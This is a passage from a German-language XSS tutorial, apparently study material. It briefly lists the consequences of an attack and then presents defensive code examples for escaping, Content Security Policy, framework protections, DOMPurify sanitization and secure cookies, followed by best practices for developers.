- Diebstahl von Authentifizierungs-Cookies
- Durchführung von Aktionen im Namen des Opfers
- Änderung von Kontoeinstellungen und Passwörtern

#### Phishing und Betrug
- Einblenden gefälschter Login-Formulare
- Umleitung auf Phishing-Seiten
- Manipulation der Benutzeroberfläche zur Täuschung

#### Malware-Verteilung
- Drive-by-Downloads von Malware
- Browser-Exploits
- Crypto-Mining im Browser des Opfers

#### Virale Verbreitung
- Self-XSS-Worms (wie der berühmte Samy-Wurm auf MySpace)
- Automatische Weiterverbreitung über Social-Media-Features

### 3.7 Notwendiges Hintergrundwissen

#### HTML und DOM
- **HTML-Syntax**: Tags, Attribute, Entitäten
- **DOM-Manipulation**: Wie JavaScript das DOM verändert
- **Event-Handling**: Wie Browser auf Events reagieren

#### JavaScript-Grundlagen
- **JavaScript-Ausführung im Browser**: Wie und wann Code ausgeführt wird
- **AJAX und Fetch API**: Wie JavaScript Netzwerkanfragen stellt
- **Closures und Scopes**: Wie JavaScript-Funktionen auf umgebende Variablen zugreifen

#### Web-Security-Grundlagen
- **Browser-Sicherheitsmodelle**: Same-Origin-Policy, Content Security Policy
- **Cookies und Web Storage**: Wie Daten im Browser gespeichert werden
- **Cross-Origin Resource Sharing (CORS)**: Wie kontrollierte domainübergreifende Anfragen erlaubt werden

### 3.8 Präventionsmaßnahmen gegen XSS

#### 3.8.1 Output-Encoding und Escaping

Das wichtigste Prinzip: Nie Benutzereingaben ungeprüft ausgeben, immer kontext-spezifisch escapen:

```javascript
// SICHER: Client-seitiges Escaping
function escapeHtml(unsafe) {
  return unsafe
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#039;");
}

// Verwendung
document.getElementById('comment-section').textContent = userComment; // Sicherer als innerHTML
// oder
document.getElementById('comment-section').innerHTML = escapeHtml(userComment); // Falls HTML-Formatierung nötig
```

In serverseitigem JavaScript (Node.js):

```javascript
// SICHER: Express.js mit escaping
const escapeHtml = require('escape-html');

app.get('/profile/:username', (req, res) => {
  const username = escapeHtml(req.params.username);
  res.send(`<h1>Profil von ${username}</h1>`);
});
```

#### 3.8.2 Content Security Policy (CSP)

CSP ist ein HTTP-Header, der dem Browser mitteilt, welche Ressourcen geladen werden dürfen:

```javascript
// SICHER: CSP-Implementation in Express.js
const helmet = require('helmet');

app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'", "trusted-scripts.com"],
    styleSrc: ["'self'", "trusted-styles.com"],
    imgSrc: ["'self'", "trusted-images.com", "data:"],
    connectSrc: ["'self'", "api.trusted-data.com"],
    reportUri: '/csp-violation-report'
  }
}));
```

Ein starker CSP-Header könnte so aussehen:

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-cdn.com; object-src 'none'; report-uri /csp-report
```

#### 3.8.3 Moderne Framework-Features

Moderne JavaScript-Frameworks bieten eingebaute XSS-Schutzmaßnahmen:

**React**:
```javascript
// SICHER: React escaped automatisch
function Comment({ comment }) {
  return <div>{comment}</div>; // Automatisches Escaping
}

// SICHERER: Mit Sanitization-Bibliothek, wenn HTML erlaubt sein muss
function SafeHtml({ htmlContent }) {
  const clean = DOMPurify.sanitize(htmlContent);
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

**Angular**:
```typescript
// SICHER: Angular escaped automatisch
@Component({
  template: `<div>{{ comment }}</div>` // Automatisches Escaping
})
export class CommentComponent {
  // ...
}
```

**Vue.js**:
```html
<!-- SICHER: Vue escaped automatisch -->
<div>{{ comment }}</div> <!-- Automatisches Escaping -->

<!-- SICHERER: Mit Sanitization, wenn HTML erlaubt sein muss -->
<div v-html="sanitizedComment"></div>

<script>
import DOMPurify from 'dompurify';

export default {
  computed: {
    sanitizedComment() {
      return DOMPurify.sanitize(this.comment);
    }
  }
}
</script>
```

#### 3.8.4 Sichere HTTP-Cookies

Schutz von Cookies vor XSS-Zugriffen:

```javascript
// SICHER: Sichere Cookie-Einstellungen in Express.js
const session = require('express-session');

app.use(session({
  name: 'sessionId',
  secret: 'your-secret-key',
  cookie: {
    httpOnly: true, // Verhindert JavaScript-Zugriff
    secure: true,   // Nur über HTTPS
    sameSite: 'strict', // Verhindert CSRF
    maxAge: 3600000 // 1 Stunde
  }
}));
```

#### 3.8.5 Input-Validierung und Sanitization

Als zusätzliche Schutzschicht:

```javascript
// SICHER: Eingabevalidierung und -bereinigung
const createDOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');

const window = new JSDOM('').window;
const DOMPurify = createDOMPurify(window);

app.post('/comments', (req, res) => {
  // Validieren und bereinigen
  const comment = req.body.comment;
  
  if (typeof comment !== 'string' || comment.length > 1000) {
    return res.status(400).json({ error: 'Invalid comment' });
  }
  
  // Erlaubte Tags und Attribute definieren
  const cleanComment = DOMPurify.sanitize(comment, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p'],
    ALLOWED_ATTR: ['href', 'target']
  });
  
  // Speichern des bereinigten Kommentars
  db.saveComment(req.user.id, cleanComment)
    .then(() => res.json({ success: true }))
    .catch(err => res.status(500).json({ error: err.message }));
});
```

### 3.9 Best Practices für Entwickler

1. **Never trust user input**: Behandeln Sie alle Eingaben als potenziell bösartig
2. **Kontext-abhängiges Encoding**: Verwenden Sie das richtige Encoding je nach Ausgabekontext (HTML, JavaScript, URLs, etc.)
3. **Implementieren Sie eine strenge Content Security Policy**: Beschränken Sie, welche Skripte ausgeführt werden dürfen
4. **Nutzen Sie moderne Frameworks korrekt**: Vertrauen Sie auf die eingebauten Schutzmaßnahmen
5. **Verwenden Sie HttpOnly, Secure und SameSite Cookies**: Schützen Sie sensible Cookies vor JavaScript-Zugriff
6. **Implementieren Sie XSS-Filter als zusätzliche Schutzschicht**: Verwenden Sie Bibliotheken wie DOMPurify
7. **Führen Sie regelmäßige Sicherheitsaudits durch**: Testen Sie Ihre Anwendung auf XSS-Schwachstellen

---

**Sie haben das Ende erreicht. Sie können nun den letzten Schritt der Studie nehmen und unter https://post.clxmi.com den finalen Post-Test durchführen.**
